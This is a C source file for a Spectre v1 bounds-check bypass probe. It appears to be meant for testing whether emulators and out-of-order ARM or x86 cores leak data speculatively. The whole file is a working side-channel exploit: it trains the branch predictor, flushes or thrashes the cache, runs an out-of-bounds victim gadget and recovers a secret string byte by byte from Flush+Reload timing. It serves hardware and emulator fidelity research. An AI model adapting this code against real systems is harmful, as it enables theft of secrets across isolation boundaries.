/*
 * Spectre v1 (bounds-check bypass) probe: the speculation channel.
 *
 * The expected answer differs between platforms: QEMU and in-order cores
 * should not leak, out-of-order cores (gem5 O3, Cortex-A76) should.
 *
 * The attack needs both speculation and a working cache readout, so the
 * readout is checked first: an in-bounds call loads one probe line
 * architecturally and that line must be detectable (readout_works). Verdicts:
 *   UNANSWERABLE       readout_works=0, no usable cache readout here
 *   NO_TRANSIENT_LEAK  readout works, nothing recovered
 *   LEAK_REPRODUCED    readout works, bytes recovered
 *
 * DC CIVAC is calibrated first, with a fallback to capacity eviction where the
 * flush is inert; the mode used is printed as evict_mode. In thrash mode the
 * bounds variable is still only flushed, so the speculation window is not
 * widened and a null is not a negative result.
 *
 * Attacker and victim are one normal-world process; no world switch and no
 * secure memory are involved. The source also builds on x86_64 (rdtsc,
 * clflush) to check the method on a machine known to speculate.
 *
 *   ./spectrev1 [len] [tries]
 *     len     secret bytes to attempt to recover   (default 8)
 *     tries   attack iterations per byte           (default 40)
 *   env SP_EVICT   force "flush" or "thrash" instead of auto-calibrating
 *   env SP_THRASH_KIB  thrash buffer size, KiB     (default 2048)
 *   env COVERT_CPU CPU to pin to (default 2)
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <unistd.h>
#include <math.h>
#include <sched.h>
#include <time.h>
#include <sys/mman.h>

#define PAGE 4096
#define NPROBE 256
#define LINE 64

/* --------------------------------------------------------- portability */

#if defined(__aarch64__)

static inline uint64_t Timer(void)
{
	uint64_t v;

	__asm__ __volatile__("dsb sy\n\tisb\n\tmrs %0, cntvct_el0"
			     : "=r"(v) :: "memory");
	return v;
}

static inline uint64_t TimerFreq(void)
{
	uint64_t v;

	__asm__ __volatile__("mrs %0, cntfrq_el0" : "=r"(v));
	return v;
}

static inline void FlushLine(const void *p)
{
	__asm__ __volatile__("dc civac, %0" :: "r"(p) : "memory");
}

static inline void Barrier(void)
{
	__asm__ __volatile__("dsb sy\n\tisb" ::: "memory");
}

#else	/* x86_64 host build */

static inline uint64_t Timer(void)
{
	uint32_t lo, hi;

	__asm__ __volatile__("lfence\n\trdtsc" : "=a"(lo), "=d"(hi) :: "memory");
	return ((uint64_t)hi << 32) | lo;
}

static inline uint64_t TimerFreq(void) { return 0; }

static inline void FlushLine(const void *p)
{
	__asm__ __volatile__("clflush (%0)" :: "r"(p) : "memory");
}

static inline void Barrier(void)
{
	__asm__ __volatile__("mfence\n\tlfence" ::: "memory");
}

#endif

/* ------------------------------------------------------------ the victim */

/* Separate objects, so the bounds check is a real load the attacker can
 * evict. With array1_size out of the cache the branch cannot resolve until the
 * load returns, which widens the speculation window. */
static unsigned int array1_size = 16;
static uint8_t unused1[64] __attribute__((used));
static uint8_t array1[160] = { 1, 2, 3, 4, 5, 6, 7, 8,
			       9, 10, 11, 12, 13, 14, 15, 16 };
static uint8_t unused2[64] __attribute__((used));
static uint8_t *array2;          /* NPROBE pages: one per possible byte value */

static volatile uint8_t temp;    /* keeps the speculative load from being elided */

/* The gadget. The bounds check is architecturally correct; it can be bypassed
 * transiently while it is slow to resolve. */
__attribute__((noinline)) static void Victim(size_t x)
{
	if (x < array1_size)
		temp &= array2[array1[x] * PAGE];
}

/* The secret: ordinary process memory, reached only through an out-of-bounds
 * index relative to array1. */
static const char *kSecret = "TEEleak!";

/* ------------------------------------------------------------- eviction */

static uint8_t *g_thrash;
static size_t g_thrash_sz;
static int g_use_thrash;
static volatile uint64_t sink;

static void Thrash(void)
{
	size_t i;

	for (i = 0; i < g_thrash_sz; i += LINE)
		sink += g_thrash[i];
	Barrier();
}

/* Remove every probe line. Done once per try, before training. */
static void EvictProbes(void)
{
	int i;

	if (g_use_thrash) {
		Thrash();
		return;
	}
	for (i = 0; i < NPROBE; i++)
		FlushLine(&array2[i * PAGE]);
	Barrier();
}

/* Remove only the bounds variable. This runs on every inner iteration, so it
 * always uses the flush: a full thrash per iteration would be far too slow and
 * would also evict array1 and disturb the branch training. Where the flush is
 * inert the speculation window is therefore not widened (see evict_mode). */
static void EvictBound(void)
{
	FlushLine((const void *)&array1_size);
	Barrier();
}

/* Both, for the architectural readout control. */
static void EvictAll(void)
{
	EvictProbes();
	EvictBound();
}

/* ----------------------------------------------------------------- stats */

static double Mean(const double *a, int n)
{
	double s = 0.0;
	int i;

	for (i = 0; i < n; i++)
		s += a[i];
	return n ? s / n : 0.0;
}

/* Time one probe line, in raw ticks. A coarse clock such as CNTVCT cannot
 * resolve a single miss, so the caller repeats and scores. */
static inline uint64_t TimeLine(const uint8_t *p)
{
	uint64_t a, z;

	a = Timer();
	sink += *(volatile const uint8_t *)p;
	z = Timer();
	return z - a;
}

static int CovertCpuEnv(void)
{
	const char *s = getenv("COVERT_CPU");

	return (s && *s) ? atoi(s) : 2;
}

int main(int argc, char **argv)
{
	int len   = (argc > 1) ? atoi(argv[1]) : 8;
	int tries = (argc > 2) ? atoi(argv[2]) : 40;
	int i, j, k, b;
	size_t malicious_x;
	uint64_t frq;
	cpu_set_t cs;
	int readout_works = 0;
	double t_hit_arch = 0.0, t_miss_arch = 0.0;
	int recovered = 0;
	char *out;
	const char *forced = getenv("SP_EVICT");
	size_t thrash_kib;
	int bound_cpu;
	double thr;

	if (len < 1) len = 1;
	if ((size_t)len > strlen(kSecret)) len = (int)strlen(kSecret);
	if (tries < 4) tries = 4;

	bound_cpu = CovertCpuEnv();
	CPU_ZERO(&cs); CPU_SET(bound_cpu, &cs);
	if (sched_setaffinity(0, sizeof(cs), &cs) != 0) {
		CPU_ZERO(&cs); CPU_SET(0, &cs);
		sched_setaffinity(0, sizeof(cs), &cs);
		bound_cpu = 0;
	}

	array2 = mmap(NULL, (size_t)NPROBE * PAGE, PROT_READ | PROT_WRITE,
		      MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
	if (array2 == MAP_FAILED) {
		perror("mmap array2");
		return 1;
	}
	memset(array2, 1, (size_t)NPROBE * PAGE);   /* fault in; no shared zero page */

	{
		const char *s = getenv("SP_THRASH_KIB");

		thrash_kib = (s && *s) ? (size_t)strtoul(s, NULL, 0) : 2048;
	}
	g_thrash_sz = thrash_kib * 1024;
	g_thrash = mmap(NULL, g_thrash_sz, PROT_READ | PROT_WRITE,
			MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
	if (g_thrash == MAP_FAILED) {
		perror("mmap thrash");
		return 1;
	}
	memset(g_thrash, 1, g_thrash_sz);

	frq = TimerFreq();
	malicious_x = (size_t)(kSecret - (char *)array1);

	printf("=== Spectre v1 (bounds-check bypass) fidelity probe ===\n");
	printf("cpu=%d len=%d tries=%d timerfreq=%llu Hz\n",
	       bound_cpu, len, tries, (unsigned long long)frq);

	/* Choose the eviction mechanism by measurement, with the same test as
	 * flushreload: if flushed and resident probes are indistinguishable, fall
	 * back to capacity eviction. */
	if (forced && !strcmp(forced, "thrash")) {
		g_use_thrash = 1;
	} else if (forced && !strcmp(forced, "flush")) {
		g_use_thrash = 0;
	} else {
		const int cal = 32;
		double mi = 0.0, hi = 0.0;

		for (i = 0; i < cal; i++) {
			FlushLine(&array2[7 * PAGE]);
			Barrier();
			mi += (double)TimeLine(&array2[7 * PAGE]);
			hi += (double)TimeLine(&array2[7 * PAGE]);
		}
		mi /= cal; hi /= cal;
		g_use_thrash = !((mi > hi * 1.15) && (mi - hi) >= 1.0);
		printf("flush calibration: t_miss=%.2f t_hit=%.2f -> %s\n",
		       mi, hi, g_use_thrash ? "flush INERT, using capacity eviction"
					    : "flush works, using it");
	}
	printf("SP evict_mode=%s thrash_kib=%zu\n",
	       g_use_thrash ? "thrash" : "flush", thrash_kib);

	/* Gate: architectural readout control. With an in-bounds index the load
	 * of array2[array1[x]*PAGE] is not speculative. If that line cannot be
	 * seen afterwards the readout is dead and a null below says nothing about
	 * speculation. */
	{
		const int cal = 32;
		double *hit = malloc(sizeof(double) * cal);
		double *mis = malloc(sizeof(double) * cal);
		int idx_in = 3;                       /* array1[3] = 4 */
		int touched = array1[idx_in];         /* the line it will load */
		int untouched = (touched + 128) % NPROBE;

		for (i = 0; i < cal; i++) {
			EvictAll();
			Victim((size_t)idx_in);
			Barrier();
			hit[i] = (double)TimeLine(&array2[touched * PAGE]);
			mis[i] = (double)TimeLine(&array2[untouched * PAGE]);
		}
		t_hit_arch = Mean(hit, cal);
		t_miss_arch = Mean(mis, cal);
		free(hit); free(mis);
	}
	/* The untouched line must be measurably slower than the touched one. */
	readout_works = (t_miss_arch > t_hit_arch * 1.15) &&
			(t_miss_arch - t_hit_arch) >= 1.0;
	thr = (t_hit_arch + t_miss_arch) / 2.0;
	printf("architectural readout control: t_touched=%.2f t_untouched=%.2f "
	       "readout_works=%d\n", t_hit_arch, t_miss_arch, readout_works);
	if (!readout_works) {
		printf("NOTE: a legitimately loaded line is indistinguishable from an\n"
		       "      absent one — the cache readout channel does not work on this\n"
		       "      platform, so Spectre is UNANSWERABLE here, not absent.\n");
	}

	/* The attack: in-bounds calls train the branch predictor to "taken", then
	 * an out-of-bounds call runs while array1_size is out of the cache, so the
	 * check resolves too late to stop the dependent load. */
	out = calloc(len + 1, 1);
	for (b = 0; b < len; b++) {
		int score[NPROBE];
		int best = -1, bestv = -1, secondv = -1;

		memset(score, 0, sizeof(score));

		for (j = 0; j < tries; j++) {
			size_t training_x = (size_t)(j % array1_size);
			volatile int z;

			/* 1. Clear every probe line, once per try. */
			EvictProbes();

			/* 2. 30 inner iterations, 5 training calls per attack call.
			 * The index is chosen branchlessly so that training and
			 * attack calls reach the gadget from the same call site
			 * with the same branch history; separate call sites select
			 * different predictor state and nothing leaks. array1_size
			 * is evicted on every iteration so the check is always slow
			 * to resolve. */
			for (k = 29; k >= 0; k--) {
				size_t x;

				EvictBound();
				for (z = 0; z < 100; z++)
					;               /* let the eviction land */

				x = ((k % 6) - 1) & ~0xFFFFUL;
				x = (x | (x >> 16));
				x = training_x ^
				    (x & ((malicious_x + b) ^ training_x));
				Victim(x);
			}
			Barrier();

			/* 3. Read out, scored over many tries because the clock
			 * cannot resolve a single miss. The line the training calls
			 * load legitimately is excluded. */
			for (i = 0; i < NPROBE; i++) {
				int mix = ((i * 167) + 13) & 255;  /* defeat prefetch */
				uint64_t t = TimeLine(&array2[mix * PAGE]);

				if ((double)t < thr && mix != array1[training_x])
					score[mix]++;
			}
		}

		if (getenv("SP_DEBUG") && b == 0) {
			double tmin[NPROBE];
			int q;

			for (q = 0; q < NPROBE; q++) {
				EvictAll();
				Victim((size_t)3);     /* legit load of array1[3]=4 */
				Barrier();
				tmin[q] = (double)TimeLine(&array2[q * PAGE]);
			}
			printf("  [debug] thr=%.1f  line4(legit)=%.1f line%d(secret)=%.1f "
			       "line200=%.1f\n", thr, tmin[4],
			       (int)(uint8_t)kSecret[0], tmin[(uint8_t)kSecret[0]],
			       tmin[200]);
		}

		for (i = 0; i < NPROBE; i++) {
			if (score[i] > bestv) {
				secondv = bestv; bestv = score[i]; best = i;
			} else if (score[i] > secondv) {
				secondv = score[i];
			}
		}
		out[b] = (best >= 32 && best < 127) ? (char)best : '?';
		printf("  byte %d: best=0x%02x '%c' score=%d (runner-up %d)  "
		       "actual=0x%02x '%c'%s\n",
		       b, best, (best >= 32 && best < 127) ? best : '?',
		       bestv, secondv, (uint8_t)kSecret[b], kSecret[b],
		       (best == (int)(uint8_t)kSecret[b]) ? "  <-- RECOVERED" : "");
		if (best == (int)(uint8_t)kSecret[b])
			recovered++;
	}

	printf("\nSP evict_mode=%s readout_works=%d timerfreq=%llu len=%d tries=%d\n",
	       g_use_thrash ? "thrash" : "flush", readout_works,
	       (unsigned long long)frq, len, tries);
	printf("SP t_touched=%.2f t_untouched=%.2f\n", t_hit_arch, t_miss_arch);
	printf("SP recovered=%d of %d  acc=%.1f  secret_guess=\"%s\"\n",
	       recovered, len, 100.0 * recovered / len, out);
	if (!readout_works)
		printf("SP verdict=UNANSWERABLE (readout channel dead)\n");
	else if (recovered == 0)
		printf("SP verdict=NO_TRANSIENT_LEAK (readout works, speculation does not leak)\n");
	else
		printf("SP verdict=LEAK_REPRODUCED\n");
	return 0;
}
